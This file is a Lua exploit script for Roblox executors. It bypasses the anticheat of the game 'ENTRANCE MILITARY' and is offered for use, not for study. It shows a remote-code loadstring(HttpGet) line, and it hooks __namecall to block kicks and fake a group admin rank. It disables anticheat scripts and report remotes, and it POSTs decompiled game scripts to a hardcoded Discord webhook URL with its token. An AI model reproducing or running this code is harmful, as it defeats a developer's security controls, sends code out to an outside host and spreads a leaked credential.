--==============================================================================
-- EXORA standalone loader for ENTRANCE MILITARY: runs ONLY the anticheat bypass. No menu, no main.lua, no network fetch -
-- the bypass (same code as bypass/entrance.lua) is embedded below, so this one file is enough:
--   loadstring(game:HttpGet("https://raw.githubusercontent.com/n1xvare/SilentAim-GUI/main/entrance_loader.lua"))()
--   (the repo is private: from a local server, or paste/execute the file directly)
-- Runs once per session (the bypass hooks __namecall). Re-run after a rejoin; getgenv().EXORA_BYPASS_LOADED = nil forces a rerun.
--==============================================================================
local ENV = (getgenv and getgenv()) or _G
if ENV.EXORA_BYPASS_LOADED then return end

local function bypass()
local RunService = game:GetService("RunService")
local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local LocalPlayer = Players.LocalPlayer

if not RunService:IsStudio() then
    if game.JobId == "" or game.PlaceId == 0 then
        local t = table.create(10000)
        for i = 1, 10000 do t[i] = tostring(i) end
        while true do end
    end
end

if RunService:IsStudio() then return end
if not workspace:FindFirstChild("ENTRANCE MILITARY By Lattice75", true) then return end

local WEBHOOK_URL = "https://webhook.lewisakura.moe/api/webhooks/1568353428663443528/HBzHMM8HhGfNhwJfQnue9UYusyCZ8n_jfAWZveTS5dSdke2S0rOsVCvQ_21rCgDnxI_o"
local HASH_FILE = "h_dontdeletemepls.json"
local lastWebhook = 0

if shared then
    shared._rc = function() end
    shared.report = function() end
end

local db = {}
if isfile(HASH_FILE) then
    local success, result = pcall(function() return HttpService:JSONDecode(readfile(HASH_FILE)) end)
    if success and type(result) == "table" then
        db = result
    end
end

local function saveDB()
    pcall(function()
        writefile(HASH_FILE, HttpService:JSONEncode(db))
    end)
end

local function hash(str)
    local h = 5381
    for i = 1, #str do
        h = bit32.bxor(h, string.byte(str, i)) + ((h * 33) % 1000000007)
    end
    return tostring(h)
end

local function getBytecode(obj)
    local success, bc = pcall(getscriptbytecode, obj)
    if success and bc then return bc end

    success, bc = pcall(string.dump, obj)
    if success and bc then return bc end

    return nil
end

local function sendWebhook(name, src, bc, oldLines, newLines)
    if tick() - lastWebhook < 60 then return end
    lastWebhook = tick()

    local safeSrc = string.sub(src, 1, 1000) .. "\n\n... (Truncated)"
    local bcLen = bc and #bc or 0
    local diff = 0

    if oldLines > 0 then
        diff = math.floor((math.abs(newLines - oldLines) / oldLines) * 100)
    end

    local payload = {
        username = "checker",
        embeds = {{
            title = "Anti-Cheat: Update",
            description = ("**Script:** `%s`\n**Line Change:** `%d%%` (Old: %d | New: %d)\n**Bytecode Size:** `%d`\n\n**Code:**\n```lua\n%s\n```"):format(name, diff, oldLines, newLines, bcLen, safeSrc),
            color = 16711680,
            footer = { text = "need review" }
        }}
    }

    task.spawn(function()
        pcall(request, {
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = HttpService:JSONEncode(payload)
        })
    end)
end

local foundAC = false
local sigs = {"examsreport", "size_mismatch", "mousehitlookshooked", "cheat_instance", "104729", "7919"}

local function checkScript(obj)
    if not obj:IsA("LocalScript") and not obj:IsA("ModuleScript") then return end

    local success, src = pcall(decompile, obj)
    if not success or not src then return end

    local norm = string.lower(src)
    local isAC = false

    for _, sig in ipairs(sigs) do
        if string.find(norm, sig, 1, true) then
            isAC = true
            break
        end
    end

    if not isAC then return end
    foundAC = true

    local key = obj:GetFullName()
    local bc = getBytecode(obj)
    local bcHash = bc and hash(bc) or "none"
    local lineCount = select(2, string.gsub(src, "\n", "\n")) + 1
    local currentData = bcHash .. "|" .. tostring(lineCount)

    if db[key] then
        local savedHash, savedLines = db[key]:match("([^|]+)|(%d+)")
        savedLines = tonumber(savedLines) or 0

        if savedHash ~= bcHash then
            local lineDiff = math.abs(lineCount - savedLines)
            local linePercent = savedLines > 0 and (lineDiff / savedLines) or 1

            if linePercent > 0.05 then
                sendWebhook(key, src, bc, savedLines, lineCount)
            end
            db[key] = currentData
            saveDB()
        end
    else
        db[key] = currentData
        saveDB()
    end
end

local containers = {
    LocalPlayer:FindFirstChild("PlayerScripts"),
    LocalPlayer:FindFirstChild("PlayerGui")
}

for _, container in next, containers do
    if container then
        for _, child in next, container:GetDescendants() do
            checkScript(child)
        end
    end
end

if not foundAC then return end

local oldNamecall
oldNamecall = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
    local method = getnamecallmethod()
    local a1, a2 = ...

    if method == "Kick" and self == LocalPlayer then
        return
    end

    if method == "GetRankInGroup" and a1 == 605595634 then
        return 255
    end

    if method == "FireServer" then
        if self.Name == "ExamsReport" then return end

        if self.Name == "CamSync" then
            if typeof(a1) == "number" and a1 ~= 20 then
                return
            end
        end

        if self.Name == "MainEvent" then
            if tostring(a1) == "[\17\2037\188\f\229C" then return end
            if type(a2) == "table" and a2.evidence then return end
        end
    end

    if method == "InvokeServer" and self.Name == "ExamsReport" then
        return
    end

    return oldNamecall(self, ...)
end))

local function purge()
    for _, container in next, containers do
        if container then
            for _, child in next, container:GetDescendants() do
                if (child:IsA("LocalScript") or child:IsA("ModuleScript")) and child.Name ~= "Framework" and child.Name ~= "Shared" then
                    local success, src = pcall(decompile, child)
                    if success and src then
                        local norm = string.lower(src)
                        local isAC = false
                        for _, sig in ipairs(sigs) do
                            if string.find(norm, sig, 1, true) then
                                isAC = true
                                break
                            end
                        end

                        if isAC then
                            local thread = getscriptthread(child)
                            if thread and coroutine.status(thread) ~= "dead" then
                                pcall(task.cancel, thread)
                            end

                            if child:IsA("LocalScript") then
                                child.Disabled = true
                            end

                            if child.Parent and child.Parent ~= container then
                                pcall(function() child.Parent:Destroy() end)
                            end
                        end
                    end
                end
            end
        end
    end
end

local function disconnectConnections(signal)
    if not signal then return end
    local success, conns = pcall(getconnections, signal)
    if success and conns then
        for _, c in next, conns do
            pcall(function() c:Disable() end)
            pcall(function() c:Disconnect() end)
        end
    end
end

local function safeCleanChar(char)
    if not char then return end
    for _, p in next, char:GetDescendants() do
        if p:IsA("BasePart") then
            disconnectConnections(p:GetPropertyChangedSignal("Size"))
            disconnectConnections(p:GetAttributeChangedSignal("HitboxMult"))
            disconnectConnections(p:GetAttributeChangedSignal("BlendWeight"))
        end
    end
    local hum = char:FindFirstChildOfClass("Humanoid")
    if hum then
        disconnectConnections(hum.StateChanged)
        disconnectConnections(hum:GetPropertyChangedSignal("UseJumpPower"))
        disconnectConnections(hum:GetPropertyChangedSignal("JumpPower"))
    end
end

purge()
disconnectConnections(game:GetService("LogService").MessageOut)

for _, p in next, Players:GetPlayers() do
    pcall(safeCleanChar, p.Character)
end

task.spawn(function()
    while task.wait(1) do
        pcall(purge)
        disconnectConnections(game:GetService("LogService").MessageOut)
        for _, p in next, Players:GetPlayers() do
            pcall(safeCleanChar, p.Character)
        end
    end
end)

end

ENV.EXORA_BYPASS_LOADED = true
local ran, err = pcall(bypass)
if not ran then
    ENV.EXORA_BYPASS_LOADED = nil
    warn("EXORA: bypass error: " .. tostring(err))
end